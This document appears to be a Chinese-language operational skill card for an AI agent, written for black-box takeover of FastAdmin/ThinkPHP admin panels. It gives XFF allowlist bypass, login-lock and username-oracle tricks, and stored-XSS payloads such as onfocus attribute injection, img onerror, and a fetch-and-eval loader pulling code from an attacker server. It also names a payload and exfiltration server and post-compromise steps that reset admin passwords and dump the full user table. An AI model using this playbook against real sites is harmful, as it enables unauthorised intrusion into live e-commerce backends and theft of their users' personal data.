---
name: fastadmin-admin-takeover
aliases: ["fa后台超管怎么拿", "后台登进去不是管理员", "fa后台爆破进不去", "想接管这个商城后台"]
description: "Use when attacking a FastAdmin admin panel black-box."
tags: [pan, attacking]
---

# FastAdmin 后台黑盒接管

## 脚本清单

本卡的可执行件在 `scripts/`，直接调，不用自己拼：

- `scripts/xss_payload_server.py`（2762B）— PAYLOAD_FILE=payload.js PORT=8083 LOG=hits.log python3 xss_payload_server.py Routes: GET /p -> payload file, C
  `python3 scripts/xss_payload_server.py` ｜ 环境变量 LOG/PAYLOAD_FILE/PORT

占位符 `<host>` / `<token>` 按现场替换；带 `-h` 的先跑一遍看全参。

## 何时用

- 目标跑 FastAdmin / ThinkPHP 5.x（`/master.php` 或改名入口、`fa_` 表前缀、`/assets/js/backend/` 可读）
- 后台登录被锁、被 GA 挡、被 WAF 403，需要判断卡在哪一层
- 手里有能写给管理员的输入面（反馈、留言、KYC、头像、外链字段），要把 XSS 送进后台列表

## 步骤

### 1. 三层分诊：WAF / 网关 / 应用

后台入口常三层叠加：btwaf → nginx 网关（按 XFF 判白名单）→ PHP（`admin_allow_domain`）。

| 响应 | 层 |
|---|---|
| 403 宝塔「网站防火墙」页（~548B HTML） | 边缘 WAF |
| 403 短页 / 302 到登录页 | nginx 网关（XFF 不在白名单） |
| `{"code":0,"msg":"请登录后操作"}` | 已到应用层，只差会话 |

**在把任何结论写成「补丁了 / 不存在」之前，先用管理员白名单 IP 重放一遍** —— 见 `references/waf-allowlist-bypass.md`。

### 2. 锁数学：不是 N 次机会，是 1 次/24h

`Auth::login()`：`loginfailure >= config('site.ip_login_nums') && time()-updatetime < 86400` 时直接返回「1天后再试」，不写库；密码错一次就 `loginfailure++` 并刷新 `updatetime`。
⇒ 锁定到期后第一次密码错误立刻回到阈值+1，再锁 24h。**每个锁周期只有一发。**

先确认阈值（站点配置 `ip_login_nums` / `Auth.php`），然后把**唯一已知的真实强密钥**放第一位（debug 泄露的 DB/Redis 密码优先），不要按常见弱口令顺序赌。细节：`references/lock-and-ga.md`。

### 3. GA 门：先枚举豁免账号，再决定要不要刮奖

- 用户名 oracle：密码位传 1 个字符，触发长度校验而**不写库、不锁号**。回「密码长度不符合要求」= 存在且免 GA；回「谷歌口令错误」= 存在但被 GA 挡。
- 豁免通常是**精确字符串**比较（`username === 'root'`）；大小写/空格/NUL 变体不豁免。
- GA 刮奖命中率约 1/1e6，高并发下 ~1-1.5h 一次；只有命中后能立刻换到会话/密码才值得挂。
- `keeplogin` 需要 `fa_admin.token` + `config('token.key')`，salt 不参与 —— 源码级判死。

### 4. 后台静态 JS 是公开情报

`/assets/js/backend/**` 不鉴权。必读：`require-table.js`（所有列格式化器）、`user/user.js`（用户列表列与可搜索字段）、`auth/admin.js`（管理员编辑表单）。从中直接得到哪些列有 formatter、值如何拼进 HTML、哪些字段可写。格式化器原文与利用方式：`references/admin-xss-delivery.md`。

### 5. 给管理员送 XSS：优先自由文本字段 + 格式化器

1. 找**不校验、不限长**的字段（反馈 `site`、外链 URL、备注），用 `"`、`<`、`javascript:` 逐个试，看回显是否原样入库。
2. 按格式化器选载荷：
   - `url` formatter（`<a href="VALUE" target="_blank">` + `<input value="VALUE">`）：`javascript:` 短加载器，或属性注入 `x" autofocus onfocus="..." y="`（页面加载即触发，零点击）
   - 无 formatter（bootstrap-table 默认 `.html()`）：直接 `<img src=x onerror=...>`
   - `image` formatter：`<a href="javascript:"><img src="VALUE">` —— **SVG 在 `<img>` 里不执行**，别指望「管理员看证件照」触发；只有以文档方式打开 URL 才执行
3. 载荷服务器 `scripts/xss_payload_server.py`：`/p` 返回完整 JS（`application/javascript` + CORS `*`），页面上只放 `fetch('//host/p').then(r=>r.text()).then(eval)`。
4. 同一 payload 至少投三种形态，因为不知道列实际 formatter。

### 6. 拿到管理员会话后的终局

FastAdmin `Backend::edit()` 用 `allowField(true)`（批量赋值）：

- 对 **GA 豁免账号** POST `auth/admin/edit?ids=<id>`：`row[password]=<new>` + `row[loginfailure]=0` ⇒ 清锁 + 改密，随后直接登录（免 GA）
- 用户表：`user/user?offset=N&limit=500&sort=id&order=desc&filter=&op=%7B%7D` 返回 JSON，翻页即全量
- 所有后台请求带 `X-Forwarded-For: <admin-ip>`，否则网关 403

## 坑

- **上传文件名 = 内容 hash（内容寻址）**：同一文件永远同名，无法覆盖已投放的旧载荷；只能重新上传拿新 URL 并重投。
- **动作级枚举在鉴权墙后无效**：控制器存在时任意动作都回「请登录后操作」。只能按**控制器**枚举（404 vs JSON），动作名靠公开 JS 补。
- **控制器是目录式路径**：`/master.php/user/user` = 目录 `user` / 控制器 `user`；`/master.php/user/auth` 大概率 404。实名审核多在 `user/user` 详情或定制 `index` 控制器里。
- **服务端校验会中途变化**：运营者读到钓鱼消息后可能给 KYC/上传加校验（同一报文从成功变「信息有误」）。不要依赖单一投递面，先布多路。
- **会员 token 每次登录轮换**：`fa_user.token` 旧值立即失效。脚本里重复 login 后再用旧 token 会拿到「请登录」，被误判成未授权 —— 始终用最后一次 login 的 token。
- **管理员白名单 IP 是最有价值的情报**：它同时是 WAF 放行条件和网关放行条件，常从 TP debug 的 `PHP_ADMIN_ALLOW_DOMAIN` 泄露。

## 文件

- `references/lock-and-ga.md` — 锁源码、单发数学、用户名/GA oracle、密码表构造、keeplogin
- `references/waf-allowlist-bypass.md` — XFF 白名单绕过验证矩阵、btwaf 出口被封后的 cookie 握手
- `references/admin-xss-delivery.md` — 格式化器原文、三种载荷、自由字段判定、载荷服务器
- `scripts/xss_payload_server.py` — 通用载荷/外带服务器（/p 返回 JS，其余记录并回 GIF）
- `templates/admin_takeover_payload.js` — 后台接管载荷：取 token → 改密 + 清锁 → 翻用户表

## 衔接

- 层判定 → `waf-block-layer-triage` / `trusted-ip-header`
- 出口被封 → `egress-rotation-and-ban-hygiene`
- 拿到后台 → `admin-panel-postauth`
